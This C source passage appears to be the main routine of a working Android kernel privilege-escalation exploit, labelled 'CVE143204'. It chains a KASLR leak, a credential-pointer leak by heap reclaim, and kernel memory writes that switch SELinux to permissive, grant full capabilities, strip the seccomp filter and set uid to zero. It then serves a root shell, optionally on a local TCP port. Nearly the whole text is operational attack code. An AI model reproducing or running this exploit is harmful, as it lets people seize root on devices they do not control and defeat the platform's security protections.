    tracefs_present =
        stat("/sys/kernel/tracing/kprobe_events", &st) == 0 ||
        stat("/sys/kernel/debug/tracing/kprobe_events", &st) == 0;
    printf("PREFLIGHT tracefs_present=%d (may be mounted after SELinux -> 0)\n",
           tracefs_present);
    if (!tracefs_present)
        warnings++;

    if (access("/data/local/tmp", W_OK | X_OK) != 0) {
        printf("PREFLIGHT tmp_writable OK=0 errno=%d\n", errno);
        warnings++;
    } else {
        printf("PREFLIGHT tmp_writable OK=1\n");
    }

    if (failures == 0) {
        printf("PREFLIGHT_OK warnings=%d\n", warnings);
        return 0;
    }
    printf("PREFLIGHT_FAIL failures=%d warnings=%d\n", failures, warnings);
    return 1;
}

static void usage(const char *program)
{
    fprintf(stderr,
            "usage: %s [--profile PATH] [--late-load]\n"
            "          [--check | --cmd COMMAND | --serve [PORT]]\n"
            "  --profile PATH   target kernel profile (default: %s)\n"
            "  --check          run non-destructive device preflight and exit\n"
            "  --late-load      after root, load the installed KernelSU/FinaSU LKM\n"
            "                   (does not clear __tracepoint_sys_exit.funcs)\n"
            "  --cmd COMMAND    after root, exec /system/bin/sh -c COMMAND\n"
            "  --serve [PORT]   after root, serve a root shell on 127.0.0.1\n"
            "                   (default port 14444)\n"
            "  no mode: interactive root shell on a tty, else root shell server\n",
            program, CVE143204_PROFILE_DEFAULT);
}

int main(int argc, char **argv)
{
    int old_cpu = -1, morph_cpu = -1, v_cpu = -1, q_cpu = -1;
    int cpus[RECLAIM_CPU_COUNT];
    cpu_set_t allowed;
    int cpu, count = 0;
    struct sock_filter *filter;
    struct leak_stage lst;
    uint64_t slide = 0;
    unsigned int i;
    bool leaked = false;
    const char *profile_path = NULL;
    const char *command = NULL;
    bool serve = false;
    bool check_only = false;
    bool late_load = false;
    int serve_port = 14444;
    char perr[256];

    setvbuf(stdout, NULL, _IOLBF, 0);
    setvbuf(stderr, NULL, _IOLBF, 0);
    install_signals();

    for (i = 1; i < (unsigned int)argc; i++) {
        if (!strcmp(argv[i], "--help") || !strcmp(argv[i], "-h")) {
            usage(argv[0]);
            return 0;
        } else if (!strcmp(argv[i], "--check")) {
            check_only = true;
        } else if (!strcmp(argv[i], "--late-load")) {
            late_load = true;
        } else if (!strcmp(argv[i], "--profile")) {
            if ((int)i + 1 >= argc) {
                usage(argv[0]);
                return 1;
            }
            profile_path = argv[++i];
        }
        else if (!strncmp(argv[i], "--profile=", 10))
            profile_path = argv[i] + 10;
        else if (!strcmp(argv[i], "--cmd")) {
            if ((int)i + 1 >= argc || command) {
                usage(argv[0]);
                return 1;
            }
            command = argv[++i];
        }
        else if (!strcmp(argv[i], "--serve")) {
            if (serve) {
                usage(argv[0]);
                return 1;
            }
            serve = true;
            if ((int)i + 1 < argc && argv[i + 1][0] >= '0' &&
                argv[i + 1][0] <= '9') {
                char *end = NULL;
                unsigned long value = strtoul(argv[++i], &end, 10);

                if (!end || *end != '\0' || value == 0 || value > 65535) {
                    usage(argv[0]);
                    return 1;
                }
                serve_port = (int)value;
            }
        }
        else {
            usage(argv[0]);
            return 1;
        }
    }
    if ((command && serve) || (check_only && (command || serve))) {
        fprintf(stderr,
                "[-] --check, --cmd and --serve are mutually exclusive\n");
        return 1;
    }
    if (!profile_path) {
        profile_path = getenv(CVE143204_PROFILE_ENV);
        if (!profile_path || !profile_path[0])
            profile_path = CVE143204_PROFILE_DEFAULT;
    }
    if (cve143204_profile_load(profile_path, &g_prof, perr, sizeof(perr)) !=
        0) {
        fprintf(stderr, "[-] profile load failed: %s\n", perr);
        return 1;
    }
    if (cve143204_profile_check_runtime(&g_prof, perr, sizeof(perr)) != 0) {
        fprintf(stderr, "[-] profile runtime check failed: %s\n", perr);
        return 1;
    }
    if (profile_geometry_check() != 0) {
        fprintf(stderr, "[-] profile geometry does not fit the chain\n");
        return 1;
    }
    printf("[*] profile=%s release=%s label=\"%s\" verified=%u\n",
           profile_path, g_prof.release, g_prof.label, g_prof.verified);
    g_deadline_ns = now_ns() + (uint64_t)GLOBAL_RUNTIME_SEC * 1000000000ULL;

    CPU_ZERO(&allowed);
    if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0) {
        perror("sched_getaffinity");
        return 1;
    }
    for (cpu = 0; cpu < CPU_SETSIZE; cpu++) {
        if (!CPU_ISSET(cpu, &allowed))
            continue;
        if (old_cpu < 0)
            old_cpu = cpu;
        else if (morph_cpu < 0)
            morph_cpu = cpu;
        else if (v_cpu < 0)
            v_cpu = cpu;
        else if (q_cpu < 0)
            q_cpu = cpu;
        count++;
    }
    if (count < 4) {
        fprintf(stderr, "[-] need 4 CPUs, have %d\n", count);
        return 1;
    }
    cpus[0] = q_cpu;
    cpus[1] = v_cpu;
    cpus[2] = morph_cpu;
    cpus[3] = old_cpu;
    printf("[*] cpus old=%d morph=%d v=%d q=%d\n", old_cpu, morph_cpu, v_cpu,
           q_cpu);
    if (check_only)
        return run_preflight(count, old_cpu, morph_cpu, v_cpu, q_cpu);
    if (late_load && resolve_manager() != 0)
        sb_log("[*] late-load manager resolution failed (continuing)\n");
    filter = build_hot_filter(HOT_X_DIVS);
    if (!filter) {
        fprintf(stderr, "[-] filter build failed\n");
        return 1;
    }

    /* Stage A: KASLR leak — sweep the timing knobs over all 4 CPU
     * rotations (16 delays x 3 leads x 4 qlags x 2 vlags = 384). */
    {
        static const unsigned int sweep_delays[16] = {
            3, 4, 5, 6, 7, 8, 9, 10, 12, 14, 16, 18, 20, 24, 28, 32
        };
        static const uint64_t sweep_leads[5] = { 0, 10000, 30000, 100000,
                                                 300000 };
        static const uint64_t sweep_qlags[4] = { 0, 2000, 10000, 50000 };
        static const uint64_t sweep_vlags[3] = { 0, 2000, 20000 };

    for (i = 0; i < 384U && !stopping(); i++) {
        int oc = old_cpu, mc = morph_cpu, vc = v_cpu, qc = q_cpu;
        int rot = i & 3;
        unsigned int tidx = (i * 97U) % 960U;
        unsigned int delay = sweep_delays[tidx & 15U];
        uint64_t lead = sweep_leads[(tidx / 16U) % 5U];
        uint64_t qlag = sweep_qlags[(tidx / 80U) % 4U];
        uint64_t vlag = sweep_vlags[(tidx / 320U) % 3U];

        if (rot == 1) {
            oc = morph_cpu;
            mc = v_cpu;
            vc = q_cpu;
            qc = old_cpu;
        } else if (rot == 2) {
            oc = v_cpu;
            mc = q_cpu;
            vc = old_cpu;
            qc = morph_cpu;
        } else if (rot == 3) {
            oc = q_cpu;
            mc = old_cpu;
            vc = morph_cpu;
            qc = v_cpu;
        }
        if ((i & 31U) == 0)
            printf("[*] leak sweep %u (delay=%u lead=%" PRIu64
                   " qlag=%" PRIu64 " vlag=%" PRIu64 ")\n",
                   i, delay, lead, qlag, vlag);
        if (run_leak_stage(&lst, i,
                           &(struct race_cfg){
                               .delay_us = delay,
                               .lead_ns = lead,
                               .q_lag_ns = qlag,
                               .v_lag_ns = vlag,
                               .port_offset = (uint16_t)((i & 0x7ffU) * 32U),
                           },
                           filter, oc, mc, vc, qc, &slide)) {
            leaked = true;
            sb_log("[*] leak success i=%u delay=%u lead=%" PRIu64
                   " qlag=%" PRIu64 " vlag=%" PRIu64 "\n",
                   i, delay, lead, qlag, vlag);
            break;
        }
    }
    }
    if (!leaked) {
        printf("LEAK_FAIL\n");
        fflush(stdout);
        for (;;)
            pause();
    }
    sb_log("[+] KASLR slide=%#" PRIx64 "\n", slide);

    /* Cred leak: binder_proc (kmalloc-1k) reclaim of the freed aux B page;
     * sq_creds-like proc->cred is read from B[1024*k]. */
    uint64_t cred = 0;
    bool got_cred = false;
    {
        static const unsigned int sweep_delays[16] = {
            3, 4, 5, 6, 7, 8, 9, 10, 12, 14, 16, 18, 20, 24, 28, 32
        };
        static const uint64_t sweep_leads[5] = { 0, 10000, 30000, 100000,
                                                 300000 };
        static const uint64_t sweep_qlags[4] = { 0, 2000, 10000, 50000 };
        static const uint64_t sweep_vlags[3] = { 0, 2000, 20000 };
        unsigned int pctr = 0;

        for (i = 0; i < 384U && !stopping(); i++) {
            int oc = old_cpu, mc = morph_cpu, vc = v_cpu, qc = q_cpu;
            int rot = i & 3;
            unsigned int tidx = (i * 97U) % 960U;
            unsigned int delay = sweep_delays[tidx & 15U];
            uint64_t lead = sweep_leads[(tidx / 16U) % 5U];
            uint64_t qlag = sweep_qlags[(tidx / 80U) % 4U];
            uint64_t vlag = sweep_vlags[(tidx / 320U) % 3U];
            struct race_cfg rcfg;
            struct leak_stage clst;
            unsigned int slot = 400U + (pctr++ % 600U);

            if (rot == 1) {
                oc = morph_cpu;
                mc = v_cpu;
                vc = q_cpu;
                qc = old_cpu;
            } else if (rot == 2) {
                oc = v_cpu;
                mc = q_cpu;
                vc = old_cpu;
                qc = morph_cpu;
            } else if (rot == 3) {
                oc = q_cpu;
                mc = old_cpu;
                vc = morph_cpu;
                qc = v_cpu;
            }
            memset(&rcfg, 0, sizeof(rcfg));
            rcfg.attempts = 1;
            rcfg.delay_us = delay;
            rcfg.lead_ns = lead;
            rcfg.q_lag_ns = qlag;
            rcfg.v_lag_ns = vlag;
            rcfg.port_offset = (uint16_t)(slot * 32U);
            if ((i & 15U) == 0)
                sb_log("[*] cred sweep %u (delay=%u lead=%" PRIu64
                       " qlag=%" PRIu64 " vlag=%" PRIu64 ")\n",
                       i, delay, lead, qlag, vlag);
            if (run_cred_leak_stage(&clst, &rcfg, filter, oc, mc, vc, qc,
                                    &cred)) {
                got_cred = true;
                sb_log("[*] cred leak success i=%u delay=%u lead=%" PRIu64
                       " qlag=%" PRIu64 " vlag=%" PRIu64 "\n",
                       i, delay, lead, qlag, vlag);
                break;
            }
        }
    }
    if (!got_cred) {
        printf("CRED_LEAK_FAIL\n");
        fflush(stdout);
        for (;;)
            pause();
    }
    sb_log("[+] cred=%#" PRIx64 "\n", cred);

    /* Write #1: SELinux -> Permissive.  selinux_state.enforcing and the
     * adjacent initialized/policycap bytes share the low 32-bit word, so
     * subtracting one is only safe when the enforcing byte is known to be
     * one.  Never write it blind: an already-permissive target would
     * borrow into the neighbouring fields. */
    {
        int se0 = read_selinux_enforce();

        if (se0 < 0) {
            if (kread_app_mode_active()) {
                sb_log("[*] app: /sys/fs/selinux/enforce unreadable under "
                       "untrusted_app; assuming enforcing=1 for write #1\n");
                se0 = 1;
            } else {
                sb_log("VERIFY_FAIL selinux enforce unreadable\n");
                for (;;)
                    pause();
            }
        }
        if (se0 == 0) {
            sb_log("[*] selinux already permissive; write #1 skipped\n");
        } else if (!do_stage_b_write(slide,
                                     g_prof.sym_selinux_state + slide +
                                         g_prof.selinux_enforcing_off,
                                     1U, "selinux_state->permissive", filter,
                                     cpus)) {
            sb_log("WRITE_FAIL selinux_state\n");
            for (;;)
                pause();
        }
    }
    {
        int se1 = read_selinux_enforce();

        if (se1 != 0) {
            if (se1 < 0 && kread_app_mode_active()) {
                sb_log("[*] app: selinux enforce still unreadable after write "
                       "#1; verification deferred to kread\n");
            } else {
                sb_log("VERIFY_FAIL selinux not permissive\n");
                for (;;)
                    pause();
            }
        } else {
            sb_log("[+] write ok: SELinux permissive\n");
        }
    }

    /* Write #2: cap_effective.lo -> 0xffffffff.  SELinux is permissive now;
     * the low 32 capability bits unlock tracefs kprobe events, giving an
     * arbitrary kernel read that verifies every later reclaim before its
     * destructive purge.  The starting effective mask is normally zero,
     * but compute the subtract delta from the live status word anyway. */
    {
        uint64_t ce0 = read_cap_eff();
        uint32_t delta = (uint32_t)ce0 - 0xffffffffU;

        if (delta != 0U &&
            !do_stage_b_write(slide,
                              cred + g_prof.cred_cap_effective_off, delta,
                              "cred->cap_effective.lo", filter, cpus)) {
            sb_log("WRITE_FAIL cred->cap_effective.lo\n");
            for (;;)
                pause();
        }
    }
    {
        uint64_t ce = read_cap_eff();

        sb_log("    CapEff now=%#" PRIx64 "\n", ce);
        if ((uint32_t)ce != 0xffffffffU) {
            sb_log("VERIFY_FAIL cred_caps=%#" PRIx64 "\n", ce);
            for (;;)
                pause();
        }
        sb_log("[+] write ok: cred->cap_effective.lo\n");
    }
    /* We now have CAP_SYS_NICE in the low effective word.  Raise the
     * exploit thread's priority so the remaining timing-sensitive UAF
     * attempts are not preempted by incidental foreground/background
     * work.  Newly created race threads inherit this nice value. */
    {
        errno = 0;
        if (setpriority(PRIO_PROCESS, 0, -20) == 0)
            sb_log("[+] priority nice=-20\n");
        else
            sb_log("[*] setpriority(-20) failed errno=%d; continuing\n",
                   errno);
    }
    if (ensure_tracefs() != 0) {
        for (;;)
            pause();
    }
    {
        uint64_t t = cred + g_prof.cred_cap_effective_off, val = 0;

        if (kread_addrs(&t, 1, &val) != 0 || val != UINT64_C(0xffffffff)) {
            sb_log("VERIFY_FAIL kread smoke val=%#" PRIx64 "\n", val);
            for (;;)
                pause();
        }
        if (kread_app_mode_active()) {
            uint64_t tse = g_prof.sym_selinux_state + slide +
                           g_prof.selinux_enforcing_off;
            uint64_t sev = 0;

            if (kread_addrs(&tse, 1, &sev) != 0 || (sev & 0xffU) != 0) {
                sb_log("VERIFY_FAIL app selinux_state.enforcing=%#" PRIx64
                       "\n", sev & 0xffU);
                for (;;)
                    pause();
            }
            sb_log("[+] app: selinux_state.enforcing verified 0 via kread\n");
        }
        g_sb_prepurge = stageb_verify_reclaim;
        sb_log("[+] kread ready; pre-purge reclaim verification armed\n");
    }
    /* App processes have a zygote seccomp filter.  After kread is armed,
     * clear this task's TIF_SECCOMP bit and seccomp.mode so that children
     * (including ksud and the late-load mount path) run filter-free. */
    if (kread_app_mode_active()) {
        if (app_clear_current_seccomp(slide, cred, filter, cpus) != 0) {
            sb_log("VERIFY_FAIL app seccomp bypass\n");
            for (;;)
                pause();
        }
    }

    /* Verified in-place cred edits via sock_ofree (each word is the 32-bit
     * subtract primitive; the verifier confirms the fake sk_buff at the
     * stale RB node before each purge, so a reclaim miss abandons the
     * victim and retries instead of crashing).  We avoid setresuid and
     * setresgid, which are known to panic after the low-word capability
     * edit; the credential fields are changed in place instead. */
    {
        struct ident_goal {
            uint64_t off;
            uint32_t delta;
            const char *name;
            int what; /* 0 uid, 1 euid, 2 securebits */
        } goals[3];
        unsigned int g, ng = 0;
        uint32_t uid0 = (uint32_t)getuid();
        uint32_t euid0 = (uint32_t)geteuid();
        int sb0 = prctl(PR_GET_SECUREBITS);

        if (sb0 < 0) {
            sb_log("VERIFY_FAIL prctl(PR_GET_SECUREBITS) errno=%d\n", errno);
            for (;;)
                pause();
        }
        if (uid0 != 0U) {
            goals[ng] = (struct ident_goal){
                g_prof.cred_uid_off, uid0, "cred->uid", 0
            };
            ng++;
        } else {
            sb_log("[*] uid already zero\n");
        }
        if (euid0 != 0U) {
            goals[ng] = (struct ident_goal){
                g_prof.cred_euid_off, euid0, "cred->euid", 1
            };
            ng++;
        } else {
            sb_log("[*] euid already zero\n");
        }
        sb_log("[*] securebits=%d\n", sb0);
        if (sb0 != 0) {
            goals[ng] = (struct ident_goal){
                g_prof.cred_securebits_off, (uint32_t)sb0,
                "cred->securebits", 2
            };
            ng++;
        }
        for (g = 0; g < ng; g++) {
            if (!do_stage_b_write(slide, cred + goals[g].off,
                                  goals[g].delta, goals[g].name, filter,
                                  cpus)) {
                sb_log("WRITE_FAIL %s\n", goals[g].name);
                for (;;)
                    pause();
            }
            if (goals[g].what == 0 && getuid() != 0) {
                sb_log("VERIFY_FAIL uid=%d\n", (int)getuid());
                for (;;)
                    pause();
            }
            if (goals[g].what == 1 && geteuid() != 0) {
                sb_log("VERIFY_FAIL euid=%d\n", (int)geteuid());
                for (;;)
                    pause();
            }
            if (goals[g].what == 2 && prctl(PR_GET_SECUREBITS) != 0) {
                sb_log("VERIFY_FAIL securebits=%d\n",
                       prctl(PR_GET_SECUREBITS));
                for (;;)
                    pause();
            }
            sb_log("[+] write ok: %s\n", goals[g].name);
        }
    }

    sb_log("uid=%d euid=%d gid=%d egid=%d CapEff=%#" PRIx64 "\n",
           (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid(),
           read_cap_eff());
    write_root_proof();

    /* cap_bset -> 0xffffffffffffffff.  With euid 0 and securebits 0,
     * execve() rebuilds permitted and effective from the bounding set, so
     * the root shell/helper keeps all capabilities after exec. */
    {
        uint64_t cb0 = read_status_cap("CapBnd:");
        uint32_t dlo = (uint32_t)cb0 - 0xffffffffU;
        uint32_t dhi = (uint32_t)(cb0 >> 32) - 0xffffffffU;

        sb_log("[*] CapBnd before=%#" PRIx64 "\n", cb0);
        if (dlo != 0U &&
            !do_stage_b_write(slide, cred + g_prof.cred_cap_bset_off, dlo,
                              "cred->cap_bset.lo", filter, cpus)) {
            sb_log("WRITE_FAIL cred->cap_bset.lo\n");
            for (;;)
                pause();
        }
        if (dhi != 0U &&
            !do_stage_b_write(slide, cred + g_prof.cred_cap_bset_off + 4U,
                              dhi, "cred->cap_bset.hi", filter, cpus)) {
            sb_log("WRITE_FAIL cred->cap_bset.hi\n");
            for (;;)
                pause();
        }
        cb0 = read_status_cap("CapBnd:");
        sb_log("[*] CapBnd after=%#" PRIx64 "\n", cb0);
        if (cb0 != UINT64_C(0xffffffffffffffff)) {
            sb_log("VERIFY_FAIL capbnd=%#" PRIx64 "\n", cb0);
            for (;;)
                pause();
        }
    }

    /* A child shell must survive exec with uid 0 and full capabilities. */
    sb_log("[*] exec caps probe:\n");
    root_exec_probe();

    if (late_load) {
        if (late_load_attempt(slide, filter, cpus) == 0)
            sb_log("LATE_LOAD_END live=1\n");
        else
            sb_log("LATE_LOAD_END live=0 (continuing with root shell)\n");
    }

    root_handoff(command, serve, serve_port);
}
